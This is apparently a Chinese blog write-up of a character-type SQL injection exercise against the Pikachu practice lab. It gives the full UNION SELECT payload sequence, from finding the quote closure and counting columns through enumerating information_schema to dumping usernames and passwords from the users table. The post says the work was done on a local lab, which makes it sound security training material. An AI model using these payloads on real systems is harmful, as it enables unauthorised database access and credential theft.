---
title: Pikachu SQL 注入（字符型）
date: 2026-12-05 21:50:00
tags:
  - Pikachu
  - SQL注入
  - 字符型
  - union select
categories:
  - 网络渗透
  - Pikachu实验
  - SQL注入
---

## 1. 找闭合方式

输入 `1'`：

{% asset_img 01.png %}
*图 1　单引号让语句报错*

MySQL 报错的固定格式是 `near '<出错片段>'`。所以去掉最外层，真正出问题的片段是 `'1''`。

**==> 闭合方式是 `'xx'`。**

让语句变合法：`1'-- -`

{% asset_img 02.png %}
*图 2　注释掉后半段，页面恢复正常*

## 2. 确认能控制条件

实验 a：`1' or '1'='1`：

{% asset_img 03.png %}
*图 3　or '1'='1 返回整表*

得到整表以及 7 个用户名。

对照实验：`1' or '1'='2`：

{% asset_img 04.png %}
*图 4　or '1'='2 返回空*

## 3. 量列数

依次输入：

```
1' order by 1-- -
1' order by 2-- -
```

{% asset_img 05.png %}
*图 5　order by 2 正常*

```
1' order by 3-- -
```

{% asset_img 06.png %}
*图 6　order by 3 报错*

**==> 有两列。**

## 4. 找回显位

```
vince' union select 1,2-- -
```

{% asset_img 07.png %}
*图 7　1 和 2 显示在页面上*

## 5. 找表名、列名

### 5.1 确认环境

身份：

```
vince' union select 1,database()-- -
```

{% asset_img 08.png %}
*图 8　当前数据库名*

```
vince' union select 1,version()-- -
```

{% asset_img 09.png %}
*图 9　数据库版本*

账号权限：

```
vince' union select 1,user()-- -
```

{% asset_img 10.png %}
*图 10　当前数据库账号*

### 5.2 拿表名

```
vince' union select 1,group_concat(table_name) from information_schema.tables where table_schema=database()-- -
```

{% asset_img 11.png %}
*图 11　当前库里的所有表*

表名：`users`。

### 5.3 拿列名

```
vince' union select 1,group_concat(column_name) from information_schema.columns where table_name='users' and table_schema=database()-- -
```

{% asset_img 12.png %}
*图 12　users 表的所有列*

## 6. 换出数据

```
vince' union select username,password from users-- -
```

{% asset_img 13.png %}
*图 13　账号与密码明文*

> 一定要注意引号的配对、还有命令末尾要注释。

> 本文实验仅在自己的本地 Pikachu 靶场中进行。
